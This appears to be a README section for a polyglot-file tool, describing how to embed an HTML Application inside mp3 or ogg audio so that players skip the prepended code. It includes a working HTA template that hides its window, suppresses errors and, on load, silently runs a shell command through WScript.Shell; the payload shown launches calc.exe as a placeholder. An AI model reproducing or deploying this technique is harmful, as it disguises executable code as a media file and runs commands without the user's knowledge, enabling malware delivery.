# PolygLOtL / Mode / HTA
- prepending, appending and even splitting HTML Application (`.hta`)
- works generally with all syncword-based audio formats (e.g. `.mp3` and `.ogg`)
- audio players are designed to search for the first/next appearance of the syncword, therefore skipping any prepended data
- html code can also be splitted and distributed between frames/pages using multiple script tags
- implementation of html application:
    ```html
    <html>
        <head>
            <HTA:APPLICATION ID="MP3Player" APPLICATIONNAME="MP3 Player" SINGLEINSTANCE="yes" BORDER="none" WINDOWSTATE="minimize" SHOWINTASKBAR="no"/>
            <script>
                window.onerror = function() {
                    return true;
                };
                window.resizeTo(1,1);
                window.moveTo(-2000,-2000);
                window.onload = function() {{
                    var shell = new ActiveXObject("WScript.Shell");
                    shell.Run("cmd.exe /c start calc.exe", 0, false);
                    window.close();
                }}
            </script>
        </head>
        <body style="visibility:hidden">
        </body>
    </html>
    ```
